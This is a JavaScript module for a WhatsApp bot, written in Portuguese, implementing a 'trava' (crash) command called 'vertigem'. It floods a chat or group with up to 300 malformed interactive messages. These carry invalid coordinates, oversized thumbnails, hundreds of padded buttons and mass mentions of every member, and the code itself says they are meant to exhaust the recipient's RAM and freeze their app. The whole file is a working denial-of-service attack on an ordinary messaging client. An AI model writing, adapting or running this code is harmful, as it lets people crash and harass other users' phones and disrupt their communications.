import { randomBytes } from "node:crypto";
import { PREFIX, BOT_NAME } from "../../../config.js";
import { DangerError } from "../../../errors/index.js";
import {
  executarTrava, novoId, limite, jids, thumbPodre, sleep,
} from "../../../utils/travaLib.js";

const VIRUS = ["🦠", "🧬", "☣️", "🦟", "💉", "🧫", "🩸", "🔬"];
const LIMITE_BYTES = 240 * 1024;

const mod = {
  slug: "vertigem",
  nome: "vertigem",
  async run(sock, jid, opts = {}) {
    const bruto = opts.bruto === "true";
    const extremo = opts.extremo === "true";
    const viewonce = opts.viewonce === "true";
    const separado = opts.separado === "true";

    const cartoes = limite(opts.n ?? opts.cartoes, 1, 300, bruto ? 120 : 30);
    const pausa = limite(opts.pausa, 60, 2000, bruto ? 90 : 250);
    const lado = limite(opts.lado, 1024, 65535, bruto ? 65535 : 16384);
    const botoes = limite(opts.botoes, 1, 200, bruto ? 200 : 80);
    const mencoes = limite(opts.mencoes, 0, 1200, bruto ? 1200 : 400);
    const charsLoc = limite(opts.charsloc, 1, 6000, bruto ? 4000 : 400);

    let charsBtn = limite(opts.chars, 1, 20000, bruto ? 2000 : 400);
    while (botoes * charsBtn > LIMITE_BYTES && charsBtn > 32) {
      charsBtn = Math.floor(charsBtn / 2);
    }

    const latBase = Number(opts.lat ?? -23.5505);
    const lngBase = Number(opts.lng ?? -46.6333);
    const raio = Number(opts.raio ?? 0.02);

    if (!Number.isFinite(latBase) || !Number.isFinite(lngBase)) {
      throw new DangerError("Coordenada base inválida.");
    }

    const thumb = thumbPodre(lado);

    let reais = [];
    if (jid.endsWith("@g.us")) {
      try {
        const meta = await sock.groupMetadata(jid);
        reais = (meta?.participants || [])
          .map((p) => p.id)
          .filter((id) => id && id !== sock.user?.id);
      } catch {
        reais = [];
      }
    }

    const lista = [...new Set([...reais, ...(mencoes ? jids(mencoes) : [])])].slice(0, 1200);
    const bloco = lista.map((j) => "@" + j.split("@")[0]).join(" ");

    for (let i = 0; i < cartoes; i++) {
      const lat = extremo ? 90 + Math.random() * 90 : latBase + (Math.random() - 0.5) * raio;
      const lng = extremo ? 180 + Math.random() * 180 : lngBase + (Math.random() - 0.5) * raio;

      const texto = `${VIRUS[i % VIRUS.length]} vertigem ${i + 1}/${cartoes} ` + "v".repeat(charsLoc);

      const local = {
        degreesLatitude: lat,
        degreesLongitude: lng,
        accuracyInMeters: extremo ? 4294967295 : 5,
        speedInMps: 30 + Math.random() * 200,
        degreesClockwiseFromMagneticNorth: Math.floor(Math.random() * 720),
        jpegThumbnail: thumb,
        name: "🦠 vertigem",
        address: texto,
        comment: texto,
        url: `https://maps.google.com/?q=${lat},${lng}`,
      };

      const cartao = {
        interactiveMessage: {
          contextInfo: {
            ...(lista.length ? { mentionedJid: lista } : {}),
            ...(separado ? { stanzaId: novoId(), participant: sock.user.id, remoteJid: jid } : {}),
          },
          header: {
            hasMediaAttachment: true,
            locationMessage: local,
          },
          body: {
            text: `${bloco ? bloco + "\n\n" : ""}${VIRUS[i % VIRUS.length]} ${BOT_NAME} passou por aqui ${i + 1}/${cartoes}`,
          },
          footer: { text: `${VIRUS[(i + 3) % VIRUS.length]} coordenada ${i + 1} — RAM em chamas` },
          nativeFlowMessage: {
            buttons: Array.from({ length: botoes }, (_, b) => ({
              name: "quick_reply",
              buttonParamsJson: JSON.stringify({
                display_text: `${VIRUS[b % VIRUS.length]} ${"x".repeat(charsBtn)}`,
                id: `v${i}-${b}`,
              }),
            })),
          },
        },
      };

      const conteudo = viewonce
        ? {
            messageContextInfo: { messageSecret: randomBytes(32) },
            viewOnceMessageV2: { message: cartao },
          }
        : cartao;

      await sock.relayMessage(jid, conteudo, { messageId: novoId() });

      if (i < cartoes - 1) await sleep(pausa);
    }

    return {
      mensagens: cartoes,
      botoes: cartoes * botoes,
      bytes: cartoes * botoes * charsBtn,
      mencoes: lista.length,
    };
  },
};

export default {
  name: "vertigem",
  description: "Localização como header do cartão, com botões e menções na mesma bolha.",
  commands: ["vertigem", "trava-vertigem"],
  usage: `${PREFIX}trava vertigem --n 30 --botoes 80 --mencoes 400`,
  handle: (ctx) => executarTrava(ctx, mod),
};